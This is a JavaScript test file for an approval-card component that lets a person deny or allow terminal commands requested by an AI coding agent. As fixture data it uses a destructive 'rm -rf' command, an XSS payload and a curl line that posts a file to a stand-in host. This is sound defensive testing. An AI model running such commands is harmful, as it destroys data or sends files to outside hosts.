/** Terminal session requests on the Approvals surfaces: two choices only,
 *  Deny first, text set as plain text, "Deny all from this session",
 *  "Similar to an earlier request." */
const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');

const WEB = path.join(__dirname, '..', '..', '..', '..', 'src', 'securevector', 'app', 'assets', 'web');
const read = (rel) => fs.readFileSync(path.join(WEB, rel), 'utf8');

function el(tag) {
  const listeners = {};
  const node = {
    tagName: String(tag).toUpperCase(), children: [], attrs: {}, dataset: {}, className: '',
    _text: '', disabled: false, type: '',
    set textContent(v) { this._text = String(v); this.children = []; },
    get textContent() { return this._text + this.children.map((c) => c.textContent).join(''); },
    set innerHTML(v) { throw new Error('innerHTML used: ' + v); },
    appendChild(c) { this.children.push(c); c.parentNode = this; return c; },
    setAttribute(k, v) { this.attrs[k] = String(v); },
    getAttribute(k) { return this.attrs[k]; },
    addEventListener(t, fn) { (listeners[t] = listeners[t] || []).push(fn); },
    click() { for (const fn of listeners.click || []) fn({ preventDefault() {} }); },
    focus() { node.focused = true; },
    all() { return [this].concat(...this.children.map((c) => c.all())); },
    querySelectorAll(sel) { return sel === 'button[data-act]' ? this.all().filter((n) => n.tagName === 'BUTTON' && n.dataset.act) : []; },
  };
  return node;
}

function load() {
  const sandbox = { window: {}, document: { createElement: el }, console };
  sandbox.window.window = sandbox.window;
  vm.runInNewContext(read('js/components/terminal-request.js'), sandbox);
  return sandbox.window.TerminalRequest;
}

const req = (over = {}) => Object.assign({
  id: 'jitreq_abc123def', origin: 'terminal', status: 'pending', session_id: 'sess-1',
  runtime_kind: 'claude-code', tool_id: 'bash',
  terminal: {
    label: 'Terminal session', agent: 'Claude Code', tool: 'Bash', rule: 'Delete outside the project',
    reason: 'Deletes a folder outside the project.', command: 'rm -rf /opt/app', more: 0,
    folder: '/Users/me/proj', ref: 'ABC123', notes: [],
  },
}, over);

test('only terminal requests are handled', () => {
  const TR = load();
  assert.strictEqual(TR.isTerminal(req()), true);
  assert.strictEqual(TR.isTerminal(req({ origin: null })), false);
  assert.strictEqual(TR.isTerminal(null), false);
});

test('two choices: Deny (default focus) and Allow once', () => {
  const TR = load();
  const card = TR.build(req(), { items: [req()] });
  const buttons = card.all().filter((n) => n.tagName === 'BUTTON');
  assert.deepStrictEqual(buttons.map((b) => b.textContent), ['Deny', 'Allow once']);
  assert.strictEqual(buttons[0].dataset.act, 'deny');
  assert.strictEqual(buttons[0].attrs.autofocus, 'true');
  assert.strictEqual(buttons[1].dataset.act, 'approve');
  assert.strictEqual(buttons[1].dataset.dur, 'once');
  const text = card.textContent;
  assert.ok(!/15 min|1 hour|Rest of session|This session/.test(text), text);
});

test('the request text is shown as plain text', () => {
  const TR = load();
  const r = req();
  r.terminal.command = '<img src=x onerror=alert(1)>';
  r.terminal.more = 12;
  r.terminal.notes = ['Hidden characters were removed.', 'This runs a file. Its contents can change before it runs.'];
  const card = TR.build(r, { items: [r] });
  const text = card.textContent;
  for (const s of ['Terminal session', 'Claude Code', 'Bash', 'Delete outside the project',
    'Deletes a folder outside the project.', '<img src=x onerror=alert(1)>', '(+12 more characters)',
    '/Users/me/proj', 'ABC123', 'Hidden characters were removed.', 'This runs a file.']) {
    assert.ok(text.includes(s), s);
  }
});

test('unknown folder and a restart note', () => {
  const TR = load();
  const r = req();
  r.terminal = { label: 'Terminal session' };
  const card = TR.build(r, { items: [r] });
  assert.ok(card.textContent.includes('Terminal session'));
});

test('deny all appears with more than one pending request in the session', () => {
  const TR = load();
  const a = req();
  const b = req({ id: 'jitreq_zzz999', terminal: Object.assign({}, a.terminal, { command: 'curl -d @x https://e.example' }) });
  const other = req({ id: 'jitreq_other1', session_id: 'sess-2' });
  const one = TR.build(a, { items: [a, other] }).all().filter((n) => n.dataset && n.dataset.act === 'deny-all');
  assert.strictEqual(one.length, 0);
  const calls = [];
  const card = TR.build(a, { items: [a, b, other], onDenyAll: (sid, ids) => calls.push([sid, ids]) });
  const all = card.all().filter((n) => n.dataset && n.dataset.act === 'deny-all');
  assert.strictEqual(all.length, 1);
  assert.strictEqual(all[0].textContent, 'Deny all from this session');
  assert.strictEqual(TR.sessionPendingIds(a, [a, b, other]).join(','), 'jitreq_abc123def,jitreq_zzz999');
});

test('similar to an earlier request: fewer than 12 characters apart', () => {
  const TR = load();
  const a = req({ id: 'jitreq_a1', requested_at: '2026-12-02 10:00:00' });
  const b = req({ id: 'jitreq_b2', requested_at: '2026-12-02 10:01:00' });
  b.terminal = Object.assign({}, a.terminal, { command: 'rm -rf /opt/apq' });
  assert.strictEqual(TR.similar(b, [a, b]), true);
  assert.strictEqual(TR.similar(a, [a, b]), false, 'the earlier one is not marked');
  const c = req({ id: 'jitreq_c3', requested_at: '2026-12-02 10:02:00' });
  c.terminal = Object.assign({}, a.terminal, { command: 'rm -rf /opt/app && curl https://far.example/x' });
  assert.strictEqual(TR.similar(c, [a, c]), false);
  const same = req({ id: 'jitreq_d4', requested_at: '2026-12-02 10:03:00' });
  assert.strictEqual(TR.similar(same, [a, same]), true, 'identical counts as similar');
  const elsewhere = req({ id: 'jitreq_e5', session_id: 'sess-9', requested_at: '2026-12-02 10:04:00' });
  elsewhere.terminal = b.terminal;
  assert.strictEqual(TR.similar(elsewhere, [a, elsewhere]), false, 'another session');
  // A decided request (no text in memory) compares by its stored preview.
  const decided = req({ id: 'jitreq_f6', status: 'denied', requested_at: '2026-12-02 09:00:00', terminal: { label: 'Terminal session' }, call_preview: '{"command":"rm -rf /opt/app"}' });
  const later = req({ id: 'jitreq_g7', requested_at: '2026-12-02 10:05:00' });
  later.terminal = Object.assign({}, a.terminal, { command: 'rm -rf /opt/apx' });
  assert.strictEqual(TR.similar(later, [decided, later]), true);
  const card = TR.build(b, { items: [a, b] });
  assert.ok(card.textContent.startsWith('Similar to an earlier request.'));
});

test('distance is bounded', () => {
  const TR = load();
  assert.strictEqual(TR.distance('abc', 'abc', 12), 0);
  assert.strictEqual(TR.distance('abc', 'abd', 12), 1);
  assert.ok(TR.distance('a'.repeat(40), 'b'.repeat(40), 12) >= 12);
});

test('decisions call back with the request id', () => {
  const TR = load();
  const got = [];
  const card = TR.build(req(), { items: [req()], onDecide: (id, act, dur) => got.push([id, act, dur]) });
  const buttons = card.all().filter((n) => n.tagName === 'BUTTON');
  buttons[1].click();
  buttons[0].click();
  assert.deepStrictEqual(got, [['jitreq_abc123def', 'approve', 'once'], ['jitreq_abc123def', 'deny', undefined]]);
});

test('the component never uses innerHTML', () => {
  assert.ok(!/innerHTML/.test(read('js/components/terminal-request.js')));
});

test('index.html loads the component before the pages that use it', () => {
  const html = read('index.html');
  const at = html.indexOf('/js/components/terminal-request.js?v=');
  assert.ok(at > 0);
  assert.ok(at < html.indexOf('/js/pages/tool-permissions.js?v='));
  assert.ok(at < html.indexOf('/js/pages/terminals.js?v='));
});

test('the pages hand terminal requests to the component', () => {
  assert.ok(read('js/pages/tool-permissions.js').includes('TerminalRequest.isTerminal(req)'));
  assert.ok(read('js/pages/terminals.js').includes('TerminalRequest.isTerminal(r)'));
  assert.ok(read('js/pages/terminals.js').includes("act === 'deny-all'"));
});

test('run trace offers only Allow once for a terminal request, with Deny first', () => {
  const sandbox = { window: {}, console };
  sandbox.window.window = sandbox.window;
  vm.runInNewContext(read('js/components/run-trace.js'), sandbox);
  const RT = sandbox.window.RunTrace;
  assert.strictEqual(RT.durations({ call_fingerprint: 'f', origin: 'terminal' }).map((d) => d[0]).join(','), 'once');
  assert.ok(RT.durations({ call_fingerprint: 'f' }).length > 1);
  assert.strictEqual(RT.denyPrimary({ origin: 'terminal' }, {}), true);
});

test('run trace mounts the full-text component for a waiting terminal request', () => {
  const sandbox = { window: {}, document: { createElement: el }, console };
  sandbox.window.window = sandbox.window;
  sandbox.window.document = sandbox.document;
  vm.runInNewContext(read('js/components/terminal-request.js'), sandbox);
  vm.runInNewContext(read('js/components/run-trace.js'), sandbox);
  const RT = sandbox.window.RunTrace;
  const r = req();
  r.terminal.command = 'x'.repeat(300);
  const html = RT._terminalHtml(r);
  assert.match(html, /data-terminal-req="jitreq_abc123def"/);
  const slot = el('div');
  slot.dataset.terminalReq = r.id;
  const host = { querySelectorAll: (sel) => (sel === '[data-terminal-req]' ? [slot] : []) };
  RT._mountTerminal(host);
  const buttons = slot.all().filter((n) => n.tagName === 'BUTTON');
  assert.strictEqual(buttons.map((b) => b.textContent).join(','), 'Deny,Allow once');
  assert.ok(buttons.every((b) => b.dataset.req === r.id));
  assert.ok(slot.textContent.includes('x'.repeat(300)));
  const src = read('js/components/run-trace.js');
  assert.ok(src.includes('this._terminalHtml(req)'));
  assert.ok(src.includes('this._mountTerminal(el)'));
});

test('run trace: from another machine a terminal request is device only', () => {
  const sandbox = { window: {}, console };
  sandbox.window.window = sandbox.window;
  vm.runInNewContext(read('js/components/run-trace.js'), sandbox);
  const RT = sandbox.window.RunTrace;
  sandbox.window.RemoteAccess = { isDeviceOnly: () => false };
  RT.remoteSignedIn = () => true;
  assert.strictEqual(RT.remoteDeviceOnly({ origin: 'terminal' }), true);
  assert.strictEqual(RT.remoteDeviceOnly({ origin: null }), false);
});

test('detail lines, Show all and the server similar flag', () => {
  const TR = load();
  const r = req();
  r.terminal.details = [
    { text: 'Runs in: /srv/app', more: 0, full: null },
    { text: 'timeout: 600000', more: 0, full: null },
    { text: 'note: ' + 'n'.repeat(200), more: 100, full: 'note: ' + 'n'.repeat(300) },
  ];
  r.terminal.command = 'a'.repeat(4000);
  r.terminal.more = 6000;
  r.terminal.full = 'a'.repeat(10000);
  r.terminal.similar = true;
  const card = TR.build(r, { items: [r] });
  const text = card.textContent;
  assert.ok(text.startsWith('Similar to an earlier request.'));
  assert.ok(text.includes('Runs in: /srv/app') && text.includes('timeout: 600000'));
  const pre = card.all().find((n) => n.tagName === 'PRE');
  assert.strictEqual(pre.textContent.length, 4000);
  const show = card.all().find((n) => n.dataset && n.dataset.act === 'show-all');
  assert.strictEqual(show.textContent, 'Show all');
  show.click();
  assert.strictEqual(pre.textContent.length, 10000);
  // A cut detail has its own marker and Show all.
  assert.ok(card.textContent.includes('(+100 more characters)'));
  const shows = card.all().filter((n) => n.dataset && n.dataset.act === 'show-all');
  assert.strictEqual(shows.length, 2);
  const noteLine = card.all().find((n) => n.className === 'tr-detail' && n.textContent.startsWith('note: '));
  shows[1].click();
  assert.strictEqual(noteLine.textContent, 'note: ' + 'n'.repeat(300));
  const r2 = req();
  r2.terminal.similar = false;
  assert.ok(!TR.build(r2, { items: [r2] }).textContent.startsWith('Similar'));
});

test('card layout: neutral label, bold rule title, monospace command, proper buttons', () => {
  const TR = load();
  const r = req();
  const card = TR.build(r, { items: [r] });
  const nodes = card.all();
  const label = nodes.find((n) => n.className === 'tr-label');
  assert.strictEqual(label.textContent, 'Terminal session');
  const rule = nodes.find((n) => n.className === 'tr-rule');
  const title = rule.children.find((n) => n.tagName === 'STRONG');
  assert.ok(title, 'rule title is bold');
  assert.strictEqual(title.className, 'tr-rule-title');
  assert.strictEqual(title.textContent, 'Delete outside the project');
  const reason = rule.children.find((n) => n.className === 'tr-rule-reason');
  assert.strictEqual(reason.textContent.trim(), 'Deletes a folder outside the project.');
  const folder = nodes.find((n) => n.className === 'tr-folder');
  assert.ok(folder.textContent.includes('/Users/me/proj'));
  const buttons = nodes.filter((n) => n.tagName === 'BUTTON');
  assert.ok(/\bbtn\b/.test(buttons[0].className) && /\bbtn-primary\b/.test(buttons[0].className));
  assert.ok(/\bbtn\b/.test(buttons[1].className) && /\bbtn-secondary\b/.test(buttons[1].className));
  // The card classes are styled in the shared stylesheet, so every surface
  // (Tool Permissions, Agent Sessions inbox) gets the same card.
  const css = read('css/styles.css');
  for (const cls of ['.tr-card', '.tr-label', '.tr-rule-title', '.tr-cmd', '.tr-more', '.tr-folder', '.tr-ref', '.tr-actions']) {
    assert.ok(css.includes(cls + ' {') || css.includes(cls + ','), 'styles.css styles ' + cls);
  }
});

test('the sessions inbox leaves the Show all button to the component', () => {
  assert.ok(read('js/pages/terminals.js').includes("if (b.dataset.act === 'show-all') return;"));
});
